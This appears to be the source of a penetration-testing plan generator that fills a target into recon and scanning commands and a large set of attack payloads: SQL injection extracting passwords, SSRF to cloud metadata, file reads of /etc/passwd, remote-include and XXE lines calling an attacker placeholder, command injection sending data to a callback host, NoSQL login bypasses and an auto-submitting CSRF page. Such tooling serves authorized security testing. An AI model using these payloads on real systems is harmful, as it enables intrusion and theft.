/**
 * generator.js — workspace.html template-filling logic.
 *
 * IMPORTANT / SAFETY NOTE:
 * This module does ONE thing: it substitutes a user-typed "target" string
 * into plain text command/payload templates and renders them as read-only,
 * copyable <code> blocks. It NEVER:
 *   - executes any command
 *   - makes any network request (fetch/XHR/WebSocket) to the target or
 *     anywhere else
 *   - auto-submits any form
 *   - validates the target against a live service
 * The target is treated purely as an opaque string. All DOM insertion of
 * user input goes through escapeHtml() to avoid any injection into this
 * page itself.
 */

(function () {
  "use strict";

  function escapeHtml(str) {
    return String(str)
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;")
      .replace(/"/g, "&quot;")
      .replace(/'/g, "&#39;");
  }

  // Strip a leading protocol + trailing slash to get a "bare host" form,
  // useful for tools that expect just a domain/IP (e.g. subfinder -d).
  function bareHost(target) {
    return target.replace(/^[a-zA-Z]+:\/\//, "").replace(/\/+$/, "").split("/")[0];
  }

  // Ensure we have a URL-ish form (adds https:// if no scheme present),
  // useful for tools that expect a full URL (e.g. httpx, nuclei -u).
  function asUrl(target) {
    if (/^[a-zA-Z]+:\/\//.test(target)) return target;
    return "https://" + target;
  }

  /* ---------------------------------------------------------------------
   * Syntax-ish highlighting: wraps flags, quoted strings, and <PLACEHOLDER>
   * tokens in spans for the CSS token colors. Purely cosmetic, no logic.
   * ------------------------------------------------------------------- */
  function highlight(cmdEscaped) {
    return cmdEscaped
      .replace(/(&lt;[A-Z_]+&gt;)/g, '<span class="tok-placeholder">$1</span>')
      .replace(/(\s)(-{1,2}[a-zA-Z][\w-]*)/g, '$1<span class="tok-flag">$2</span>')
      .replace(/(&#39;[^&]*?&#39;)/g, '<span class="tok-str">$1</span>');
  }

  /* ---------------------------------------------------------------------
   * Template definitions. Each entry: { label, cmd } where cmd is a plain
   * string template already containing the substituted target.
   * Grouped by phase -> tool groups, matching the brief's structure.
   * ------------------------------------------------------------------- */
  function buildTemplates(target) {
    var host = bareHost(target);
    var url = asUrl(target);
    var urlNoScheme = host;

    return {
      recon: [
        {
          group: "Subdomain Enumeration",
          items: [
            { label: "subfinder", cmd: "subfinder -d " + host + " -all -o subfinder_" + host + ".txt" },
            { label: "amass (passive)", cmd: "amass enum -passive -d " + host + " -o amass_" + host + ".txt" }
          ]
        },
        {
          group: "Alive Host Check",
          items: [
            { label: "httpx", cmd: "cat subfinder_" + host + ".txt | httpx -title -status-code -tech-detect -o httpx_" + host + ".txt" },
            { label: "httprobe", cmd: "cat subfinder_" + host + ".txt | httprobe > alive_" + host + ".txt" }
          ]
        }
      ],
      enumeration: [
        {
          group: "Nmap Scan Profiles",
          items: [
            { label: "Quick scan (top ports)", cmd: "nmap -T4 -F " + host },
            { label: "Full port scan", cmd: "nmap -p- -T4 " + host + " -oN nmap_full_" + host + ".txt" },
            { label: "Service/version detection", cmd: "nmap -sV -sC -p- " + host + " -oN nmap_sv_" + host + ".txt" },
            { label: "Script scan (vuln scripts)", cmd: "nmap --script vuln " + host + " -oN nmap_vuln_" + host + ".txt" }
          ]
        },
        {
          group: "Tech Fingerprinting",
          items: [
            { label: "whatweb", cmd: "whatweb -a 3 " + url },
            { label: "wappalyzer-cli", cmd: "wappalyzer " + url + " --pretty" }
          ]
        },
        {
          group: "URL / Endpoint Discovery",
          items: [
            { label: "gau", cmd: "gau " + host + " | tee gau_" + host + ".txt" },
            { label: "waybackurls", cmd: "waybackurls " + host + " | tee wayback_" + host + ".txt" },
            { label: "katana", cmd: "katana -u " + url + " -d 3 -jc -o katana_" + host + ".txt" }
          ]
        },
        {
          group: "Secrets in JS / Repos",
          items: [
            { label: "secretfinder", cmd: "python3 SecretFinder.py -i " + url + " -o cli" },
            { label: "trufflehog (filesystem/repo)", cmd: "trufflehog filesystem ./" + host + "-source --only-verified" }
          ]
        },
        {
          group: "Directory / File Brute Force",
          items: [
            { label: "ffuf", cmd: "ffuf -u " + url + "/FUZZ -w /usr/share/wordlists/<WORDLIST>.txt -mc 200,204,301,302,307,401,403 -o ffuf_" + host + ".json" },
            { label: "gobuster", cmd: "gobuster dir -u " + url + " -w /usr/share/wordlists/<WORDLIST>.txt -t 50 -o gobuster_" + host + ".txt" },
            { label: "dirsearch", cmd: "dirsearch -u " + url + " -w /usr/share/wordlists/<WORDLIST>.txt -e php,asp,aspx,jsp,html,js -o dirsearch_" + host + ".txt" }
          ]
        }
      ],
      scanning: [
        {
          group: "Template-based Vulnerability Scanning",
          items: [
            { label: "nuclei", cmd: "nuclei -u " + url + " -t ~/nuclei-templates/ -severity low,medium,high,critical -o nuclei_" + host + ".txt" }
          ]
        },
        {
          group: "SQLi Scanning (manual injection points required)",
          items: [
            {
              label: "sqlmap (base template — fill in auth/injection flags yourself)",
              cmd: "sqlmap -u '" + url + "/<ENDPOINT>?<PARAM>=1' " +
                "--cookie='<COOKIE>' --data='<DATA>' --batch --level=2 --risk=2 -o"
            }
          ]
        }
      ],
      exploitPrep: {
        xss: [
          { label: "Basic script alert", cmd: "<script>alert(1)</script>" },
          { label: "IMG onerror", cmd: "<img src=x onerror=alert(document.domain)>" },
          { label: "SVG onload", cmd: "<svg onload=alert(1)>" },
          { label: "Test URL with reflected param", cmd: url + "/search?q=<script>alert(1)</script>" },
          { label: "Polyglot payload", cmd: "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */onerror=alert(1) )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert(1)//>\\x3e" }
        ],
        sqli: [
          { label: "Classic OR bypass", cmd: "' OR 1=1-- -" },
          { label: "Classic OR bypass (double quote)", cmd: "\" OR 1=1-- -" },
          { label: "UNION SELECT column probe", cmd: "' UNION SELECT NULL,NULL,NULL-- -" },
          { label: "UNION SELECT data extraction probe", cmd: "' UNION SELECT username,password,NULL FROM users-- -" },
          { label: "Boolean-based blind probe", cmd: url + "/item?id=1' AND 1=1-- -" },
          { label: "Time-based blind probe (MySQL)", cmd: "' AND SLEEP(5)-- -" }
        ],
        ssrf: [
          { label: "Cloud metadata endpoint (AWS/IMDS — well-known test target)", cmd: "http://169.254.169.254/latest/meta-data/" },
          { label: "Internal loopback probe", cmd: url + "/fetch?url=http://127.0.0.1:80/" },
          { label: "Internal service probe via target param", cmd: url + "/proxy?url=http://internal-service.local/" },
          { label: "File scheme SSRF probe", cmd: url + "/fetch?url=file:///etc/passwd" }
        ],
        lfiRfi: [
          { label: "Classic traversal (etc/passwd)", cmd: "../../../../../../etc/passwd" },
          { label: "Traversal via param on target", cmd: url + "/download?file=../../../../etc/passwd" },
          { label: "PHP filter wrapper (source disclosure)", cmd: url + "/index.php?page=php://filter/convert.base64-encode/resource=index" },
          { label: "RFI probe (requires attacker-controlled host)", cmd: url + "/index.php?page=http://<ATTACKER_HOST>/shell.txt" },
          { label: "Null byte / double encoding variant", cmd: "..%252f..%252f..%252fetc%252fpasswd" }
        ],
        crlf: [
          { label: "CRLF header injection probe", cmd: url + "/redirect?url=%0d%0aSet-Cookie:%20injected=1" },
          { label: "CRLF response splitting probe", cmd: url + "/?x=%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK" }
        ],
        openRedirect: [
          { label: "Open redirect test param", cmd: url + "/login?next=https://evil-attacker-controlled.example/" },
          { label: "Open redirect via protocol-relative", cmd: url + "/out?url=//evil-attacker-controlled.example" }
        ],
        xxe: [
          { label: "Classic XXE — file read (/etc/passwd)", cmd:
            "curl -X POST " + url + "/<XML_ENDPOINT> -H 'Content-Type: application/xml' --data-binary @- <<'EOF'\n" +
            "<?xml version=\"1.0\"?>\n" +
            "<!DOCTYPE foo [ <!ENTITY xxe SYSTEM \"file:///etc/passwd\"> ]>\n" +
            "<foo>&xxe;</foo>\n" +
            "EOF" },
          { label: "XXE file-read variant (Windows target)", cmd:
            "<?xml version=\"1.0\"?>\n" +
            "<!DOCTYPE foo [ <!ENTITY xxe SYSTEM \"file:///C:/Windows/win.ini\"> ]>\n" +
            "<foo>&xxe;</foo>" },
          { label: "SSRF-via-XXE (out-of-band / internal probe)", cmd:
            "<?xml version=\"1.0\"?>\n" +
            "<!DOCTYPE foo [ <!ENTITY xxe SYSTEM \"http://169.254.169.254/latest/meta-data/\"> ]>\n" +
            "<foo>&xxe;</foo>" },
          { label: "Blind XXE via external DTD (requires attacker-controlled host)", cmd:
            "<?xml version=\"1.0\"?>\n" +
            "<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM \"http://<ATTACKER_HOST>/evil.dtd\"> %xxe; ]>\n" +
            "<foo>&exfil;</foo>" }
        ],
        ssti: [
          { label: "Polyglot detection probe (math marker across engines)", cmd: "${7*7}{{7*7}}<%= 7*7 %>#{7*7}" },
          { label: "Jinja2 (math marker)", cmd: "{{7*7}}" },
          { label: "Ruby ERB (math marker)", cmd: "<%= 7*7 %>" },
          { label: "Ruby Slim/Haml-style (math marker)", cmd: "#{7*7}" },
          { label: "JS template literal style (math marker)", cmd: "${7*7}" },
          { label: "Jinja2 RCE probe — TEST ONLY, confirm sandboxed/authorized target first", cmd:
            url + "/render?input={{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}" }
        ],
        cmdInjection: [
          { label: "Classic semicolon chain", cmd: "; id" },
          { label: "Pipe chain", cmd: "| id" },
          { label: "Backtick substitution", cmd: "`id`" },
          { label: "Dollar-paren substitution", cmd: "$(id)" },
          { label: "Test URL with injected param", cmd: url + "/ping?host=127.0.0.1;id" },
          { label: "Blind/out-of-band probe via placeholder callback (use your own Burp Collaborator / webhook.site URL)", cmd:
            url + "/ping?host=127.0.0.1;curl%20http://<YOUR_COLLABORATOR_OR_WEBHOOK_PLACEHOLDER>/$(id%20|%20base64)" }
        ],
        nosqli: [
          { label: "MongoDB always-true operator ($gt on empty string)", cmd:
            '{"username": {"$gt": ""}, "password": {"$gt": ""}}' },
          { label: "MongoDB $ne login bypass", cmd:
            '{"username": "admin", "password": {"$ne": null}}' },
          { label: "Login bypass via curl (JSON body, operator injection)", cmd:
            "curl -X POST " + url + "/<LOGIN_ENDPOINT> -H 'Content-Type: application/json' " +
            "--data '{\"username\":{\"$ne\":null},\"password\":{\"$ne\":null}}'" },
          { label: "Operator injection via query-string param ($where / regex)", cmd:
            url + "/search?filter[$where]=this.password.match(/.*/)" },
          { label: "$regex probe for blind data extraction", cmd:
            '{"username": "admin", "password": {"$regex": "^a"}}' }
        ],
        graphql: [
          { label: "Full introspection query (schema dump)", cmd:
            "query IntrospectionQuery {\n  __schema {\n    types { name kind fields { name args { name } } }\n  }\n}" },
          { label: "Introspection via curl", cmd:
            "curl -X POST " + url + "/graphql -H 'Content-Type: application/json' " +
            "--data '{\"query\":\"{ __schema { types { name } } }\"}'" },
          { label: "Alias-based batching — rate-limit / brute-force bypass (one HTTP request, many ops)", cmd:
            "query {\n  a: login(user: \"<USER>\", pass: \"<GUESS_1>\") { token }\n" +
            "  b: login(user: \"<USER>\", pass: \"<GUESS_2>\") { token }\n" +
            "  c: login(user: \"<USER>\", pass: \"<GUESS_3>\") { token }\n}" },
          { label: "Array-based query batching bypass (JSON array of operations in one request)", cmd:
            "curl -X POST " + url + "/graphql -H 'Content-Type: application/json' --data '[" +
            "{\"query\":\"{login(user:\\\"<USER>\\\",pass:\\\"<GUESS_1>\\\"){token}}\"}," +
            "{\"query\":\"{login(user:\\\"<USER>\\\",pass:\\\"<GUESS_2>\\\"){token}}\"}]'" }
        ],
        smuggling: [
          { label: "CL.TE probe — raw request TEXT TEMPLATE (send via Burp Repeater / raw socket tool, not auto-sent)", cmd:
            "POST " + urlNoScheme + " HTTP/1.1\n" +
            "Host: " + host + "\n" +
            "Content-Length: 13\n" +
            "Transfer-Encoding: chunked\n\n" +
            "0\n\n" +
            "SMUGGLED" },
          { label: "TE.CL probe — raw request TEXT TEMPLATE (front-end honors CL, back-end honors TE)", cmd:
            "POST " + urlNoScheme + " HTTP/1.1\n" +
            "Host: " + host + "\n" +
            "Content-Length: 4\n" +
            "Transfer-Encoding: chunked\n\n" +
            "5c\n" +
            "<SMUGGLED_REQUEST_HERE>\n" +
            "0\n\n" },
          { label: "TE.TE obfuscation probe — duplicate/obfuscated Transfer-Encoding header (TEXT TEMPLATE only)", cmd:
            "POST " + urlNoScheme + " HTTP/1.1\n" +
            "Host: " + host + "\n" +
            "Content-Length: 6\n" +
            "Transfer-Encoding: chunked\n" +
            "Transfer-Encoding: x\n\n" +
            "0\n\n" }
        ]
      }
    };
  }

  // CSRF PoC generator — produces a plain HTML *text* snippet, never
  // rendered live / injected as a real iframe / auto-submitted on this page.
  function buildCsrfPoc(target) {
    var url = asUrl(target);
    return (
      "<!-- CSRF PoC template: fill in <ENDPOINT> and <FIELD_NAME>/<VALUE> for the\n" +
      "     real state-changing request (e.g. change-email, transfer-funds).\n" +
      "     This is displayed as TEXT ONLY — copy it into its own .html file\n" +
      "     yourself to test, on a target you are authorized to test. -->\n" +
      "<html>\n" +
      "  <body onload=\"document.forms[0].submit()\">\n" +
      "    <form action=\"" + url + "/<ENDPOINT>\" method=\"POST\">\n" +
      "      <input type=\"hidden\" name=\"<FIELD_NAME>\" value=\"<VALUE>\" />\n" +
      "    </form>\n" +
      "  </body>\n" +
      "</html>"
    );
  }

  /* ---------------------------------------------------------------------
   * Rendering
   * ------------------------------------------------------------------- */
  var codeBlockCounter = 0;

  function renderCodeBlock(label, cmd) {
    codeBlockCounter++;
    var id = "cb-" + codeBlockCounter;
    var escaped = escapeHtml(cmd);
    return (
      '<div class="tool-item">' +
      '<div class="tool-item-label">' + escapeHtml(label) + "</div>" +
      '<div class="code-block">' +
      '<div class="code-block-header"><span>' + escapeHtml(label) + '</span>' +
      '<button type="button" class="copy-btn" data-copy-target="#' + id + '">Copy</button></div>' +
      '<pre id="' + id + '"><code>' + highlight(escaped) + "</code></pre>" +
      "</div></div>"
    );
  }

  // Plain-language one-liners shown under each group heading, so a
  // beginner knows what a group of commands is FOR before reading them.
  var GROUP_BLURB = {
    "Subdomain Enumeration": "Finds the sub-addresses of a site, like shop.example.com or mail.example.com.",
    "Alive Host Check": "Checks which of those addresses are really online.",
    "Nmap Scan Profiles": "Nmap knocks on a computer's doors (called ports) to see which ones are open.",
    "Tech Fingerprinting": "Works out which software and technology the site is built with.",
    "URL / Endpoint Discovery": "Collects old and hidden web addresses that belong to the site.",
    "Secrets in JS / Repos": "Looks for passwords and keys that were left in code by mistake.",
    "Directory / File Brute Force": "Guesses folder and file names to find pages that are not linked anywhere.",
    "Template-based Vulnerability Scanning": "Runs a library of ready-made checks for known bugs.",
    "SQLi Scanning (manual injection points required)": "Tests a form field for SQL injection. You must pick the field yourself.",
    "Reflected XSS": "Test strings that try to make the page run a script.",
    "SQL Injection": "Test strings that try to change the question the site asks its database.",
    "SSRF": "Test links that try to make the server visit private addresses.",
    "LFI / RFI": "Test paths that try to read files from the server, or load a file from elsewhere.",
    "CRLF Injection": "Test strings that try to sneak extra lines into the server's reply.",
    "Open Redirect": "Test links that try to send visitors to another site.",
    "XXE (XML External Entity)": "Test XML that tries to make the server read its own files.",
    "SSTI (Server-Side Template Injection)": "Test strings that try to run code inside the page template.",
    "Command Injection": "Test strings that try to run operating-system commands.",
    "NoSQL Injection": "Test inputs that try to trick a NoSQL database, such as MongoDB.",
    "GraphQL Introspection &amp; Abuse": "Test queries that list everything a GraphQL API can do, or overuse it.",
    "HTTP Request Smuggling (raw request templates — not sent by this page)": "Raw requests that try to confuse two servers about where one request ends.",
    "CSRF Auto-Submit PoC (template — not executed on this page)": "A small web page that sends a request for the visitor. Use it only to prove the bug."
  };
  var PHASE_BLURB = {
    "phase-recon": "Find out what exists. Look for the target's sub-addresses and see which ones are online.",
    "phase-enum": "Look closer. Find open ports, hidden folders and the software the target runs.",
    "phase-scan": "Let tools check for known weak spots. Always confirm each result by hand.",
    "phase-exploit": "Payloads are small test inputs that try to trigger a bug. Use them only on systems you may test."
  };

  function groupHead(title) {
    var b = GROUP_BLURB[title];
    return "<h4>" + title + "</h4>" + (b ? '<p class="group-blurb">' + b + "</p>" : "");
  }

  function renderGroup(group) {
    var html = groupHead(escapeHtml(group.group));
    html += group.items.map(function (item) { return renderCodeBlock(item.label, item.cmd); }).join("");
    return html;
  }

  // Purely cosmetic: a small inline-SVG <use> referencing the icon sprite
  // that js/main.js injects once per page (no new logic, no escaping
  // change — just which decorative icon id is chosen per phase).
  var PHASE_ICON_ID = {
    "phase-recon": "icon-phase-recon",
    "phase-enum": "icon-phase-enum",
    "phase-scan": "icon-phase-scan",
    "phase-exploit": "icon-phase-exploit"
  };

  function renderPhase(id, title, groupsHtml, openByDefault) {
    var iconId = PHASE_ICON_ID[id] || "icon-phase-recon";
    return (
      '<details class="phase-section" ' + (openByDefault ? "open" : "") + '>' +
      '<summary><svg class="icon phase-icon"><use href="#' + iconId + '"></use></svg> ' +
      escapeHtml(title) + '<span class="chevron">▸</span></summary>' +
      '<div class="phase-body">' + (PHASE_BLURB[id] ? '<p class="phase-blurb">' + PHASE_BLURB[id] + "</p>" : "") + groupsHtml + "</div>" +
      "</details>"
    );
  }

  function generateAll(target) {
    var t = buildTemplates(target);

    var reconHtml = t.recon.map(renderGroup).join("");
    var enumHtml = t.enumeration.map(renderGroup).join("");
    var scanHtml = t.scanning.map(renderGroup).join("");

    var expHtml = "";
    expHtml += groupHead("Reflected XSS") + t.exploitPrep.xss.map(function (i) { return renderCodeBlock(i.label, i.cmd); }).join("");
    expHtml += groupHead("SQL Injection") + t.exploitPrep.sqli.map(function (i) { return renderCodeBlock(i.label, i.cmd); }).join("");
    expHtml += groupHead("SSRF") + t.exploitPrep.ssrf.map(function (i) { return renderCodeBlock(i.label, i.cmd); }).join("");
    expHtml += groupHead("LFI / RFI") + t.exploitPrep.lfiRfi.map(function (i) { return renderCodeBlock(i.label, i.cmd); }).join("");
    expHtml += groupHead("CRLF Injection") + t.exploitPrep.crlf.map(function (i) { return renderCodeBlock(i.label, i.cmd); }).join("");
    expHtml += groupHead("Open Redirect") + t.exploitPrep.openRedirect.map(function (i) { return renderCodeBlock(i.label, i.cmd); }).join("");
    expHtml += groupHead("XXE (XML External Entity)") + t.exploitPrep.xxe.map(function (i) { return renderCodeBlock(i.label, i.cmd); }).join("");
    expHtml += groupHead("SSTI (Server-Side Template Injection)") + t.exploitPrep.ssti.map(function (i) { return renderCodeBlock(i.label, i.cmd); }).join("");
    expHtml += groupHead("Command Injection") + t.exploitPrep.cmdInjection.map(function (i) { return renderCodeBlock(i.label, i.cmd); }).join("");
    expHtml += groupHead("NoSQL Injection") + t.exploitPrep.nosqli.map(function (i) { return renderCodeBlock(i.label, i.cmd); }).join("");
    expHtml += groupHead("GraphQL Introspection &amp; Abuse") + t.exploitPrep.graphql.map(function (i) { return renderCodeBlock(i.label, i.cmd); }).join("");
    expHtml += groupHead("HTTP Request Smuggling (raw request templates — not sent by this page)") + t.exploitPrep.smuggling.map(function (i) { return renderCodeBlock(i.label, i.cmd); }).join("");
    expHtml += groupHead("CSRF Auto-Submit PoC (template — not executed on this page)") +
      renderCodeBlock("csrf-poc.html (copy into your own file)", buildCsrfPoc(target));

    var container = document.getElementById("results-container");
    if (!container) return;

    container.innerHTML =
      renderPhase("phase-recon", "Phase 1 — Recon", reconHtml, true) +
      renderPhase("phase-enum", "Phase 2 — Enumeration", enumHtml, false) +
      renderPhase("phase-scan", "Phase 3 — Vulnerability Scanning", scanHtml, false) +
      renderPhase("phase-exploit", "Phase 4 — Exploitation Prep (payload templates)", expHtml, false);

    document.getElementById("workspace-actions").style.display = "flex";

    // Stash the full plain-text plan for the "download as .txt" button.
    container.setAttribute("data-current-target", target);
    window._vaptCurrentPlanText = buildPlanText(target, t);

    // Re-run the heuristic syntax highlighter over the freshly-rendered
    // code blocks (each generation replaces results-container's innerHTML
    // with brand-new <pre><code> elements, so they're never already
    // marked data-highlighted).
    if (window.VaptHighlight) window.VaptHighlight.applyHighlighting(container);
  }

  function buildPlanText(target, t) {
    var lines = [];
    lines.push("VAPT Recon Plan");
    lines.push("Target: " + target);
    lines.push("Generated: " + new Date().toISOString());
    lines.push("Authorization reminder: only run these against systems you own or are authorized to test.");
    lines.push("");

    function pushGroup(title, items) {
      lines.push("## " + title);
      items.forEach(function (i) { lines.push("# " + i.label); lines.push(i.cmd); lines.push(""); });
    }

    lines.push("=== PHASE 1: RECON ===");
    t.recon.forEach(function (g) { pushGroup(g.group, g.items); });

    lines.push("=== PHASE 2: ENUMERATION ===");
    t.enumeration.forEach(function (g) { pushGroup(g.group, g.items); });

    lines.push("=== PHASE 3: VULNERABILITY SCANNING ===");
    t.scanning.forEach(function (g) { pushGroup(g.group, g.items); });

    lines.push("=== PHASE 4: EXPLOITATION PREP (payload templates) ===");
    pushGroup("Reflected XSS", t.exploitPrep.xss);
    pushGroup("SQL Injection", t.exploitPrep.sqli);
    pushGroup("SSRF", t.exploitPrep.ssrf);
    pushGroup("LFI / RFI", t.exploitPrep.lfiRfi);
    pushGroup("CRLF Injection", t.exploitPrep.crlf);
    pushGroup("Open Redirect", t.exploitPrep.openRedirect);
    pushGroup("XXE (XML External Entity)", t.exploitPrep.xxe);
    pushGroup("SSTI (Server-Side Template Injection)", t.exploitPrep.ssti);
    pushGroup("Command Injection", t.exploitPrep.cmdInjection);
    pushGroup("NoSQL Injection", t.exploitPrep.nosqli);
    pushGroup("GraphQL Introspection & Abuse", t.exploitPrep.graphql);
    pushGroup("HTTP Request Smuggling (raw request templates — do not send without authorization)", t.exploitPrep.smuggling);
    lines.push("# CSRF auto-submit PoC (save as its own .html file, do not host unless authorized)");
    lines.push(buildCsrfPoc(target));
    lines.push("");

    return lines.join("\n");
  }

  function downloadPlan(target) {
    var text = window._vaptCurrentPlanText;
    if (!text) return;
    var safeName = (bareHost(target) || "target").replace(/[^a-zA-Z0-9.-]/g, "_");
    var blob = new Blob([text], { type: "text/plain;charset=utf-8" });
    var a = document.createElement("a");
    a.href = URL.createObjectURL(blob);
    a.download = "recon-plan-" + safeName + ".txt";
    document.body.appendChild(a);
    a.click();
    document.body.removeChild(a);
    URL.revokeObjectURL(a.href);
  }

  window.VaptGenerator = {
    generateAll: generateAll,
    downloadPlan: downloadPlan,
    escapeHtml: escapeHtml
  };
})();
